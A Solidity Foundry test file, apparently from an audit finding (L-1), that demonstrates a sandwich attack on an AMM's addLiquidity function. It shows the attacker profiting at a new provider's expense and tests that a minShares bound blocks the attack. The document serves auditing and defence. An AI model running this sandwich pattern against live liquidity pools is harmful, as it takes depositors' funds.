// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {BaseTest} from "../utils/Base.t.sol";
import {SandbagHub} from "../../src/SandbagHub.sol";
import {PmAmmMath} from "../../src/libraries/PmAmmMath.sol";
import {console2} from "forge-std/console2.sol";

/// addLiquidity has no price bound and no minimum shares. A deposit made while the pool is pushed far from fair
/// value adds liquidity at the skewed state; reversing the push then trades against the enlarged pool, and the
/// new provider pays for it.
contract Audit_AddLiquiditySandwich is BaseTest {
    address internal mallory = makeAddr("mallory");
    uint256 internal mk;

    function setUp() public override {
        super.setUp();
        usdc.mint(mallory, 10_000e6);
        vm.prank(mallory);
        usdc.approve(address(hub), type(uint256).max);
        mk = _market(_event(), 1_000e6);
    }

    /// Mark-to-market value of `who`'s positions and pool share at price p (WAD).
    function _value(address who, uint256 p) internal view returns (uint256) {
        SandbagHub.Market memory m = hub.getMarket(mk);
        uint256 s = hub.sharesOf(mk, who);
        uint256 y = hub.balanceOf(who, _yes(mk)) + (m.totalShares == 0 ? 0 : m.xBal * s / m.totalShares);
        uint256 n = hub.balanceOf(who, _no(mk)) + (m.totalShares == 0 ? 0 : m.yBal * s / m.totalShares);
        return (y * p + n * (1e18 - p)) / 1e18;
    }

    function _sandwich(bool withVictim) internal returns (int256 malloryPnl, uint256 victimValue) {
        uint256 m0 = usdc.balanceOf(mallory);
        vm.prank(mallory);
        uint256 yes = hub.buy(mk, 1, 3_000e6, 0, mallory); // push YES to ~0.97
        if (withVictim) {
            vm.prank(bob);
            hub.addLiquidity(mk, 1_000e6, 0, bob);
        }
        vm.prank(mallory);
        hub.sell(mk, 1, yes, 0, mallory);
        malloryPnl = int256(usdc.balanceOf(mallory)) - int256(m0);
        victimValue = _value(bob, hub.priceOf(mk));
    }

    function test_sandwich_baselineLosesOnlyFees() public {
        (int256 pnl,) = _sandwich(false);
        console2.log("round trip without a victim, mallory pnl (1e6)", pnl);
        assertLt(pnl, 0);
    }

    function test_sandwich_takesFromTheNewProvider() public {
        uint256 p0 = hub.priceOf(mk);
        (int256 pnl, uint256 victimValue) = _sandwich(true);
        console2.log("price before / after (1e18)", p0, hub.priceOf(mk));
        console2.log("mallory pnl (1e6)", pnl);
        console2.log("bob deposited 1000e6, now worth at the final price (1e6)", victimValue);
        console2.log("bob's value at the pre-attack price (1e6)", _value(bob, p0));
        assertGt(pnl, 0, "sandwich is profitable");
        assertLt(victimValue, 950e6, "provider loses >5% of the deposit");
    }

    /// Fix (audit L-1): a provider who quotes minShares from the pool it saw is protected; the skewed add reverts.
    function test_sandwich_minSharesProtectsTheProvider() public {
        SandbagHub.Market memory m = hub.getMarket(mk);
        uint256 mx = m.xBal > m.yBal ? m.xBal : m.yBal;
        uint256 quoted = 1_000e6 * m.totalShares / mx; // what bob sees before the attack
        vm.prank(mallory);
        hub.buy(mk, 1, 3_000e6, 0, mallory);
        vm.prank(bob);
        vm.expectRevert(SandbagHub.Slippage.selector);
        hub.addLiquidity(mk, 1_000e6, quoted * 99 / 100, bob);
    }
}
